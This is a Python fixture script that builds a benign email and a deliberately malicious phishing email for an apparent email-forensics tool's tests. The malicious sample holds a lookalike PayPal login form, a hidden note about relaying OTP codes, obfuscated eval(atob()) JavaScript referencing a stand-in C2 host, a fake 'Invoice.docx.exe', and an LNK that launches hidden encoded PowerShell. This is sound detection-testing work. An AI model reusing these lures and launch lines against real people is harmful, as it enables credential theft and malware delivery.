"""Build the end-to-end sample messages.

Both samples are written as real RFC 5322 messages so the loader is exercised
through the same code path a real file takes. The malicious one is built from the
same binary fixtures the attachment suite uses, so a flag found in it can be
traced back to the parser that should have found it.
"""
from __future__ import annotations

import base64
import sys
import email.policy
from email.message import EmailMessage
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from tests.make_fixtures import (
    make_lnk,
    make_pdf,
    make_pe,
    make_wrapper_zip,
    OUT,
)

HERE = Path(__file__).resolve().parent
SAMPLES = HERE / "samples"

# RFC 5322 separates headers and body lines with CRLF. as_bytes() defaults to
# compat32, which emits bare LF, so the bytes depended on nothing at all and yet
# clashed with the CRLF a core.autocrlf=true checkout produced. Pinning the
# policy makes the file RFC-correct and identical on every machine.
_SMTP = email.policy.SMTP


def pin_boundaries(msg: EmailMessage, tag: str) -> EmailMessage:
    """Replace the random multipart boundaries with fixed ones.

    ``set_content`` and ``add_alternative`` pick their boundary from
    ``email.generator._make_boundary``, which calls ``random.randrange``. Left
    alone, every run rewrites both samples with a fresh boundary, so the working
    tree is permanently dirty after ``run_tests.py`` and a diff of the fixtures
    is pure noise. Pinning them also makes the samples byte-reproducible, which
    matters for a forensics tool where the same input must yield the same bytes.

    The boundary must differ between the alternative and mixed containers, and
    stay inside the 70-character limit RFC 2046 sets, or a body line could
    collide with it.
    """
    seen = 0
    for part in msg.walk():
        if part.get_content_maintype() == "multipart":
            seen += 1
            part.set_boundary(f"=_{tag}_{seen:02d}_phishforensics_fixed=")
    return msg


def build_malicious() -> bytes:
    msg = EmailMessage()
    msg["Date"] = "Wed, 14 Jan 2026 03:22:11 +0000"
    msg["From"] = "PayPal Billing <billing@paypa1-secure-login.test>"
    msg["To"] = "victim@example.com"
    msg["Subject"] = "Urgent: invoice attached - action required"
    msg["Message-ID"] = "<20260114032211.9f2a@paypa1-secure-login.test>"
    msg["Reply-To"] = "billing@paypa1-secure-login.test"
    msg["Return-Path"] = "bounce@paypa1-secure-login.test"
    msg["MIME-Version"] = "1.0"

    # A realistic Received chain. These headers are stamped by each hop, so they
    # are the part of the trace an attacker cannot write themselves.
    #
    # Folding is written straight into the header store because
    # ``msg["Received"] = value`` refuses any value containing a newline. That
    # refusal is the email library protecting you from header injection; here
    # the newlines are the legitimate continuation whitespace of a folded
    # header, and folding Received is what real MTAs do.
    msg._headers.append(("Received",
                         "from sender-isp.example (mail.sender-isp.example [198.51.100.7])\n"
                         "\tby c2.evil.test with SMTP id 99f1a2\n"
                         "\tfor <victim@example.com>; Wed, 14 Jan 2026 03:22:10 +0000"))
    msg._headers.append(("Received",
                         "from c2.evil.test (c2.evil.test [203.0.113.45])\n"
                         "\tby mx.receiving-host.example with ESMTP id abc123\n"
                         "\tfor <victim@example.com>; Wed, 14 Jan 2026 03:22:11 +0000"))

    # Received-SPF is the one header a sender cannot forge, so it is included
    # to show the tool reading a trusted signal rather than assuming failure.
    msg["Received-SPF"] = (
        "pass (paypa1-secure-login.test: domain of billing@paypa1-secure-login.test "
        "designates 203.0.113.45 as permitted sender) client-ip=203.0.113.45;"
    )
    msg["Authentication-Results"] = (
        "mx.evil.test; spf=fail smtp.mailfrom=billing@paypa1-secure-login.test;"
        " dkim=none; dmarc=fail header.from=paypa1-secure-login.test"
    )

    # A comment and a hidden div are things only the source reader sees.
    html = """<html><head><title>Secure Billing Verification</title>
<style>.x{position:absolute;left:-9999px}</style></head>
<body>
<!-- staging relay: hxxps://c2.evil.test/gate.php -->
<p>Hello,</p>
<p>We noticed an unusual sign-in. Confirm your account within 24 hours.</p>
<form action="https://paypa1-secure-login.test/verify/session" method="post">
  <input type="email" name="login_email" placeholder="Email or phone">
  <input type="password" name="login_pass">
  <input type="hidden" name="flow" value="urgent-lock">
  <input type="submit" value="Log in">
</form>
<div style="display:none">Operator note: collect the OTP and relay it to
collector@evil.test. Ref {flag{HTML_HIDDEN_NOTE_3b81}}</div>
<img src="https://track.evil.test/o.gif" width="1" height="1" alt="">
<p><a href="https://paypa1-secure-login.test/verify">Verify my account</a></p>
<p>Base64 phase key: __B64__</p>
<script>eval(atob("__JS__"));</script>
</body></html>"""
    b64_key = base64.b64encode(b"flag{BASE64_BODY_5e2a}").decode()
    js_payload = base64.b64encode(
        b"var u='https://c2.evil.test/drop.js';document.write(u);").decode()
    # str.format is unusable here: the template is full of CSS and flag braces.
    html = html.replace("__B64__", b64_key).replace("__JS__", js_payload)

    msg.set_content(
        "Hello,\n\n"
        "We noticed an unusual sign-in to your account.\n"
        "Confirm your account within 24 hours: https://paypa1-secure-login.test/verify\n\n"
        "PayPal Billing\n"
    )
    msg.add_alternative(html, subtype="html")

    msg.add_attachment(
        make_pe(strings=["This program cannot be run in DOS mode.", "kernel32.dll",
                         "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"],
                 extra_tail=b"\x00" * 24 + b"flag{PE_SAMPLE_9d41}"),
        maintype="application", subtype="octet-stream", filename="Invoice.docx.exe")

    msg.add_attachment(
        make_lnk(target=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                 arguments="-nop -w hidden -enc SQBFAFgA"),
        maintype="application", subtype="octet-stream", filename="OpenInvoice.lnk")

    msg.add_attachment(
        make_pdf(),
        maintype="application", subtype="pdf", filename="statement.pdf")

    msg.add_attachment(
        make_wrapper_zip(),
        maintype="application", subtype="zip", filename="archive.zip")

    return pin_boundaries(msg, "mal").as_bytes(policy=_SMTP)


def build_benign() -> bytes:
    msg = EmailMessage()
    msg["Date"] = "Thu, 15 Jan 2026 09:05:00 +0000"
    msg["From"] = "Northwind Analytics <no-reply@northwind-analytics.example>"
    msg["To"] = "victim@example.com"
    msg["Subject"] = "Your January usage summary"
    msg["Message-ID"] = "<20260115090500.4411@northwind-analytics.example>"
    msg["Reply-To"] = "support@northwind-analytics.example"
    msg["MIME-Version"] = "1.0"
    # Real mail always carries a Received chain. Leaving it out would make the
    # benign sample trip the "headers were stripped" check for a fake reason.
    msg._headers.append(("Received",
                         "from mail.northwind-analytics.example "
                         "(mail.northwind-analytics.example [192.0.2.31])\n"
                         "\tby mx.receiving-host.example with ESMTP id 7c1d22\n"
                         "\tfor <victim@example.com>; Thu, 15 Jan 2026 09:05:00 +0000"))
    msg["Authentication-Results"] = (
        "mx.northwind-analytics.example; spf=pass smtp.mailfrom=no-reply@"
        "northwind-analytics.example; dkim=pass header.d=northwind-analytics.example;"
        " dmarc=pass header.from=northwind-analytics.example"
    )

    html = """<html><head><title>Your January usage summary</title></head>
<body style="font-family:sans-serif;color:#222">
<h1>January usage</h1>
<p>Hello,</p>
<p>Your account used <b>1,204</b> API calls in January. No action is needed.</p>
<p><a href="https://northwind-analytics.example/usage/january">View the full breakdown</a></p>
<img src="https://northwind-analytics.example/assets/logo.png" width="140" height="48" alt="Northwind Analytics">
<p>&copy; 2026 Northwind Analytics &middot; <a href="https://northwind-analytics.example/legal/privacy">Privacy</a></p>
</body></html>"""

    msg.set_content(
        "Hello,\n\n"
        "Your account used 1,204 API calls in January. No action is needed.\n\n"
        "View the full breakdown: https://northwind-analytics.example/usage/january\n\n"
        "-- Northwind Analytics\n"
    )
    msg.add_alternative(html, subtype="html")
    return pin_boundaries(msg, "ben").as_bytes(policy=_SMTP)


def main() -> None:
    SAMPLES.mkdir(parents=True, exist_ok=True)
    (SAMPLES / "malicious.eml").write_bytes(build_malicious())
    (SAMPLES / "benign.eml").write_bytes(build_benign())
    print(f"wrote {SAMPLES/'malicious.eml'} ({(SAMPLES/'malicious.eml').stat().st_size} bytes)")
    print(f"wrote {SAMPLES/'benign.eml'} ({(SAMPLES/'benign.eml').stat().st_size} bytes)")


if __name__ == "__main__":
    main()